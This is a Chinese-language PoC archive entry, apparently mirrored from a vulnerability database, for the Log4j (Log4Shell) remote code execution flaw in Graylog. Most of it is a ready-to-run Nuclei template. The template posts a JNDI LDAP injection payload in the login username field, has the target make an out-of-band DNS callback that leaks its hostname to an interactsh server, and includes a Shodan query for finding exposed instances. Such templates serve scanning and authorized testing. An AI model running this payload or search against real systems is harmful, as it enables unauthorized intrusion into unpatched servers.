---
title: 'graylog-log4j-rce: Graylog (Log4j) - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: graylog
product: Graylog
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/graylog-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/Lybd4R9l8v-95bgeth6LZu7yHmXGgoL6ZWT6QRTS5twtndL1eESyFcW2v3XXv_8uQNNMLUDdPzOYR8fYvJ3gpG-0iOL8TXfVeCs
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/graylog-log4j-rce.yaml
- https://community.graylog.org/t/log4j-vulnerability-cve-2021-44228/22010
- https://graylog.org/resources/how-to-detect-log4j-rce-with-graylog-and-greynoise/
- https://www.cybersecurity-help.cz/vdb/SB2021121428
- https://graylog.org/post/graylog-update-for-log4j/
- https://community.graylog.org/t/question-about-log4j-vulnerability-cve-2021-44228/22038
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://logging.apache.org/log4j/2.x/security.html
---

# graylog-log4j-rce: Graylog (Log4j) - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Lybd4R9l8v-95bgeth6LZu7yHmXGgoL6ZWT6QRTS5twtndL1eESyFcW2v3XXv_8uQNNMLUDdPzOYR8fYvJ3gpG-0iOL8TXfVeCs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Graylog
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Graylog is susceptible to remote code execution via the Apache Log4j 2 library prior to 2.15.0 by recording its own log information, specifically with specially crafted values sent as user input. Apache Log4j2 2.0-beta9 through 2.15.0 (excluding security releases 2.12.2, 2.12.3, and 2.3.1) JNDI features used in configuration, log messages, and parameters do not protect against attacker-controlled LDAP and other JNDI-related endpoints. An attacker who can control log messages or log message parameters can execute arbitrary code loaded from LDAP servers when message lookup substitution is enabled.

## PoC

```yaml
id: graylog-log4j-rce

info:
  name: Graylog (Log4j) - Remote Code Execution
  author: DhiyaneshDK
  severity: critical
  description: Graylog is susceptible to remote code execution via the Apache Log4j 2 library prior to 2.15.0 by recording its own log information, specifically with specially crafted values sent as user input. Apache Log4j2 2.0-beta9 through 2.15.0 (excluding security releases 2.12.2, 2.12.3, and 2.3.1) JNDI features used in configuration, log messages, and parameters do not protect against attacker-controlled LDAP and other JNDI-related endpoints. An attacker who can control log messages or log message parameters can execute arbitrary code loaded from LDAP servers when message lookup substitution is enabled.
  reference:
    - https://www.graylog.org/post/graylog-update-for-log4j
    - https://logging.apache.org/log4j/2.x/security.html
    - https://nvd.nist.gov/vuln/detail/CVE-2021-44228
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cve-id: CVE-2021-44228
    cwe-id: CWE-77,CWE-502
    cpe: cpe:2.3:a:graylog:graylog:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Graylog Web Interface"
    product: graylog
    vendor: graylog
  tags: cve,cve2021,rce,jndi,log4j,graylog,kev,oast,vuln
variables:
  rand1: '{{rand_int(111, 999)}}'
  rand2: '{{rand_int(111, 999)}}'

http:
  - raw:
      - |
        POST /api/system/sessions HTTP/1.1
        Host: {{Hostname}}
        Accept: application/json
        X-Requested-With: XMLHttpRequest
        X-Requested-By: XMLHttpRequest
        Content-Type: application/json
        Origin: {{BaseURL}}
        Referer: {{BaseURL}}

        {"username":"${jndi:ldap://${:-{{rand1}}}${:-{{rand2}}}.${hostName}.username.{{interactsh-url}}}","password":"admin","host":"{{Hostname}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'X-Graylog-Node-Id:'

      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: regex
        part: interactsh_request
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

    extractors:
      - type: kval
        kval:
          - interactsh_ip

      - type: regex
        part: interactsh_request
        group: 2
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'

      - type: regex
        part: interactsh_request
        group: 1
        regex:
          - '\d{6}\.([a-zA-Z0-9\.\-]+)\.([a-z0-9]+)\.([a-z0-9]+)\.([a-z0-9]+)\.\w+'
# digest: 4a0a00473045022100cc1152a9212c603fe44c1b8da5a290f8e12166368b0ebefdad9eb03f17b3a310022020d3c623c9ef204f4cfd8cbafaaa5c6e6632a9bccdb4a4a9eb207c5dd1737ddd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_graylog-log4j-rce-graylog-log4j-remote-code-execution.yaml`](../../pocs/2025/2025_graylog-log4j-rce-graylog-log4j-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/graylog-log4j-rce.yaml
- https://community.graylog.org/t/log4j-vulnerability-cve-2021-44228/22010
- https://graylog.org/resources/how-to-detect-log4j-rce-with-graylog-and-greynoise/
- https://www.cybersecurity-help.cz/vdb/SB2021121428
- https://graylog.org/post/graylog-update-for-log4j/
- https://community.graylog.org/t/question-about-log4j-vulnerability-cve-2021-44228/22038
- https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- https://logging.apache.org/log4j/2.x/security.html
